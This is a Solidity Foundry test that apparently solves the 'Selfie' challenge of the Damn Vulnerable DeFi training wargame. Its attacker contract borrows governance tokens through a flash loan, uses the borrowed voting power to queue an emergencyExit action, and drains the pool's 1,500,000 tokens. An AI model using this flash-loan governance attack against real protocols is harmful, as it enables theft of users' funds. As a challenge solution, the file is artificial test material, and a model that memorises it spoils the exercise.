// SPDX-License-Identifier: MIT
pragma solidity =0.8.25;

import {Test, console} from "forge-std/Test.sol";
import {DamnValuableVotes} from "dvd/DamnValuableVotes.sol";
import {SimpleGovernance} from "dvd/selfie/SimpleGovernance.sol";
import {SelfiePool} from "dvd/selfie/SelfiePool.sol";
import {IERC3156FlashBorrower} from "@openzeppelin/contracts/interfaces/IERC3156FlashBorrower.sol";
import {IERC20} from "@openzeppelin/contracts/interfaces/IERC20.sol";

// C-B: SimpleGovernance flash-loan voting -> queue SelfiePool.emergencyExit -> drain 1,500,000 DVV.
// Mirrors test/selfie/Selfie.t.sol setUp, acts only as `player`.
contract CB_Selfie is Test {
    address deployer = makeAddr("deployer");
    address player = makeAddr("player");
    address recovery = makeAddr("recovery");

    uint256 constant TOKEN_INITIAL_SUPPLY = 2_000_000e18;
    uint256 constant TOKENS_IN_POOL = 1_500_000e18;

    DamnValuableVotes token;
    SimpleGovernance governance;
    SelfiePool pool;

    function setUp() public {
        startHoax(deployer);
        token = new DamnValuableVotes(TOKEN_INITIAL_SUPPLY);
        governance = new SimpleGovernance(token);
        pool = new SelfiePool(token, governance);
        token.transfer(address(pool), TOKENS_IN_POOL);
        vm.stopPrank();
    }

    function test_CB_selfie() public {
        vm.startPrank(player, player);
        SelfieAttacker attacker = new SelfieAttacker(pool, governance, token);
        uint256 actionId = attacker.queueEmergencyExit(recovery);
        vm.stopPrank();

        // Wait out the governance action delay (2 days), then anyone can execute.
        vm.warp(block.timestamp + governance.getActionDelay() + 1);

        vm.prank(player, player);
        governance.executeAction(actionId);

        // Impact
        assertEq(token.balanceOf(address(pool)), 0, "Pool still has tokens");
        assertEq(token.balanceOf(recovery), TOKENS_IN_POOL, "Not enough tokens in recovery");
        console.log("Queued actionId:          ", actionId);
        console.log("Pool DVV balance:         ", token.balanceOf(address(pool)));
        console.log("Recovery DVV balance:     ", token.balanceOf(recovery));
    }
}

contract SelfieAttacker is IERC3156FlashBorrower {
    bytes32 private constant CALLBACK_SUCCESS = keccak256("ERC3156FlashBorrower.onFlashLoan");

    SelfiePool immutable pool;
    SimpleGovernance immutable governance;
    DamnValuableVotes immutable token;
    address recovery;
    uint256 public actionId;

    constructor(SelfiePool _pool, SimpleGovernance _gov, DamnValuableVotes _token) {
        pool = _pool;
        governance = _gov;
        token = _token;
    }

    function queueEmergencyExit(address _recovery) external returns (uint256) {
        recovery = _recovery;
        uint256 amount = pool.maxFlashLoan(address(token));
        pool.flashLoan(this, address(token), amount, "");
        return actionId;
    }

    function onFlashLoan(address, address, uint256 amount, uint256, bytes calldata)
        external
        returns (bytes32)
    {
        // Gain flash-loaned voting power, enough to pass the >50% threshold.
        token.delegate(address(this));
        // Queue the drain, sending the pool's whole balance to recovery.
        actionId = governance.queueAction(
            address(pool), 0, abi.encodeCall(SelfiePool.emergencyExit, (recovery))
        );
        // Approve repayment of the zero-fee loan.
        token.approve(address(pool), amount);
        return CALLBACK_SUCCESS;
    }
}
